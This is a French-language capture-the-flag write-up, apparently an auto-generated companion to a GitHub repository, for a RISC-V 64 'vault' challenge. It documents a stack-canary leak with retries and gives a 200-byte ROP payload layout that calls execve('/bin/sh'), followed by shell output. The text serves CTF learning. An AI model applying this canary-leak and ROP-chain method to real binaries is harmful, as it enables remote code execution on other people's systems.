# PWN#Epsilon — vault RISC-V 64 (canary leak + syscall ROP)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-00FBCBB62689B1A1`
> Repository: DazBot13-boopt/ctf-writeups
> Original path: pwn/pwn-epsilon.md
> Source: https://github.com/DazBot13-boopt/ctf-writeups/blob/71fa81a37e3725bc3e52100f0353e77d5884b185/pwn/pwn-epsilon.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** Unknown
**Difficulty:** 

## Description

Résolu. Shell distant obtenu (uid=65534(nobody)), flag lu via cat /flag/flag.txt : <REDACTED_FLAG>. Le vrai flag n'est pas conservé dans le dépôt.

## Concept

Résolu. Shell distant obtenu (uid=65534(nobody)), flag lu via cat /flag/flag.txt : <REDACTED_FLAG>. Le vrai flag n'est pas conservé dans le dépôt.

## Objective

Reproduce the documented solution for PWN#Epsilon — vault RISC-V 64 (canary leak + syscall ROP) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Fuite du canari
- Chaîne d'exploitation
- Validation observée

## Tools

pwntools

## Phases

### analysis: Fuite du canari

Payload de nom : A*64 + B. canary = b"\x00" + leak[65:72]. Piège : un des 7 octets suivants peut être un 0x00 aléatoire ; %s s'arrête alors avant les 7 octets. La fuite est courte et il faut se reconnecter jusqu'à obtenir 7 octets pleins (40 à 60 tentatives suffisent en pratique).

**Expected:** Hello, AAAA...B | canari[1:8]

### exploitation: Chaîne d'exploitation

Objectif : execve("/bin/sh", NULL, NULL) (syscall 221). Payload de 200 octets : Région ROP (offsets relatifs à sp au premier gadget) : Déroulé : 1. ret vers G_a1 : a1 = 0, saute à G_a2, sp += 0x20. 2. G_a2 : a2 = 0, a0 += a2, saute à G_a0, sp += 0x20. 3. G_a0 : a0 = "/bin/sh", saute au stub execve, sp += 0x30. 4. li a7, 221 ; ecall → shell. Le payload est envoyé en réponse à vault keeper: , puis les commandes sont envoyées sur le shell.

Documented artifact:
0x08  p64(0)        -> a1 = 0
0x18  p64(G_a2)     -> ra
0x28  p64(0)        -> a2 = 0  (c.add a0, a2 : a0 += 0)
0x38  p64(G_a0)     -> ra
0x58  p64(BINSH)    -> a0 = "/bin/sh"
0x68  p64(EXECVE)   -> ra = li a7,221 ; ecall

**Expected:** [0..63]    A*64                  filler jusqu'au canari
[64..71]   canary
[72..79]   S*8                   saved s0 (junk)
[80..87]   G_a1                  adresse de retour
[88..199]  région ROP contrôlée (0x70 octets)

### analysis: Validation observée

L'exploit est reproductible : seul le canari change entre deux connexions, et il est refuité à chaque fois. Voir epsilon_exploit.py (script local) pour l'implémentation pwntools.

**Expected:** $ id
uid=65534(nobody) gid=65534(nogroup) groups=65534(nogroup)
$ cat /flag/flag.txt
<REDACTED_FLAG>

## Source

- Repository: `DazBot13-boopt/ctf-writeups`
- Path: `pwn/pwn-epsilon.md`
- Commit: `71fa81a37e3725bc3e52100f0353e77d5884b185`
- URL: https://github.com/DazBot13-boopt/ctf-writeups/blob/71fa81a37e3725bc3e52100f0353e77d5884b185/pwn/pwn-epsilon.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
